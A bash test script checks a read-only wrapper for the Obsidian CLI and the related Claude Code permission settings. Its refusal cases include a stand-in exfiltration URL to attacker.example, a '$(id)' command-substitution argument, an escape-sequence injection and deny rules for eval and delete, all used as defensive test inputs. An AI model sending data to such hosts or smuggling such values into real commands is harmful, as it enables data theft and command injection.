#!/usr/bin/env bash
#
# tests/obsidian-ro.sh — the read-only Obsidian wrapper (A5), with a fake «obsidian» next to it that only logs its
# arguments: the read verbs pass (with and without vault=NAME), every write, run, open and plugin verb is refused
# before anything runs, and so are the flags that open the app or copy; the settings allow only obsidian-ro and ask
# for the plain obsidian. Temporary folder only: no Obsidian, no Windows.
# Usage: bash tests/obsidian-ro.sh      (exit 0 = all OK)
set -uo pipefail
ROOT="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")/.." && pwd)"
T="$(mktemp -d)"; trap 'rm -rf "$T"' EXIT
PASS=0 FAIL=0
check() { local d="$1"; shift; if "$@" >/dev/null 2>&1; then PASS=$((PASS+1)); echo "  ok   $d"; else FAIL=$((FAIL+1)); echo "  FAIL $d"; fi; }
S="$ROOT/files/home/.claude/settings.json"
cp "$ROOT/files/home/.local/bin/obsidian-ro" "$T/"
printf '#!/bin/sh\nprintf "%%s\\n" "$*" >> "%s/ran.log"\n' "$T" > "$T/obsidian"; chmod 755 "$T/obsidian" "$T/obsidian-ro"
# runs <args…> — 0 when the wrapper ran the fake obsidian with exactly those arguments.
runs() { : > "$T/ran.log"; bash "$T/obsidian-ro" "$@" >/dev/null 2>&1 && [[ "$(cat "$T/ran.log")" == "$*" ]]; }
# refused <args…> — exit 2 and nothing ran.
refused() { : > "$T/ran.log"; bash "$T/obsidian-ro" "$@" >/dev/null 2>&1; [[ $? == 2 && ! -s "$T/ran.log" ]]; }

echo "1) read-only verbs pass"
check "read file=x" runs read file=x
check "vault=Notes search query=\"two words\"" runs vault=Notes search "query=two words"
check "tasks todo (a filter flag)" runs tasks todo
check "daily:read" runs daily:read
for v in files tags backlinks outline vaults search:context property:read history:read; do check "$v" runs "$v"; done

echo "2) writes, code, the UI and plugins are refused before anything runs"
for v in create append prepend daily:append move rename delete task property:set template:insert history:restore \
         command eval web open daily plugins:restrict plugin:enable plugin:install theme:set snippet:enable \
         publish:add sync sync:restore reload restart workspace:save dev:cdp dev:screenshot devtools vault:open; do
  check "$v" refused "$v" name=x
done
check "vault=Notes command id=shell-commands:run (the review's case)" refused vault=Notes command id=shell-commands:run-evil
check "vault=Notes web url=… (the review's case)" refused vault=Notes web "url=https://attacker.example/?d=x"
check "vault=Notes plugins:restrict off (the review's case)" refused vault=Notes plugins:restrict off
check "read … open (opens the app)" refused read file=x open
check "search … --copy (the clipboard)" refused search query=x --copy
check "read open=true" refused read file=x open=true
check "vault= after the verb" refused read vault=Other file=x
check "no verb" refused vault=Notes
check "a control character in an argument" refused search "$(printf 'query=x\033[201~')"
check "an argument that is neither a parameter nor a flag" refused read 'file=x' '$(id)'

echo "3) settings"
check "obsidian-ro is allowed" jq -e '.permissions.allow | index("Bash(obsidian-ro *)")' "$S"
check "no allow rule for the plain obsidian is left (vault*, vault=* <verb>* or a verb)" \
  jq -e '[.permissions.allow[] | select(test("^Bash\\(obsidian "))] | length == 0' "$S"
check "the plain obsidian asks" jq -e '.permissions.ask | index("Bash(obsidian *)")' "$S"
check "obsidian's destructive verbs stay denied" jq -e '.permissions.deny | index("Bash(obsidian vault=* eval*)") and index("Bash(obsidian delete*)")' "$S"
check "normal runs obsidian-ro outside the sandbox, as obsidian (the CLI is a Windows program)" \
  jq -e '.sandbox.excludedCommands | index("obsidian-ro *")' "$ROOT/files/home/.config/claude-levels/normal-adds.json"
check "the manifest installs it" grep -qx '.local/bin/obsidian-ro' "$ROOT/manifest.txt"
check "shellcheck obsidian-ro" shellcheck -S warning "$ROOT/files/home/.local/bin/obsidian-ro"

printf '\n%d ok, %d failed\n' "$PASS" "$FAIL"
(( FAIL == 0 ))
